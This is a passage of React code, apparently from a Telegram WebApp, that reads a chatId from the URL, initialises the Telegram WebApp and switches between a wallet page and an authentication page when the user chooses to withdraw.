      const urlParams = new URLSearchParams(window.location.search)
      const chatIdParam = urlParams.get("chatId")

      if (chatIdParam) {
        setChatId(chatIdParam)
      }

      if (window.Telegram?.WebApp) {
        const tg = window.Telegram.WebApp
        tg.ready()
        tg.expand()
      }
    }
  }, [])

  if (currentPage === "auth") {
    return <AuthPage onBack={() => setCurrentPage("wallet")} chatId={chatId} />
  }

  return <WalletPage onWithdraw={() => setCurrentPage("auth")} chatId={chatId} />
}
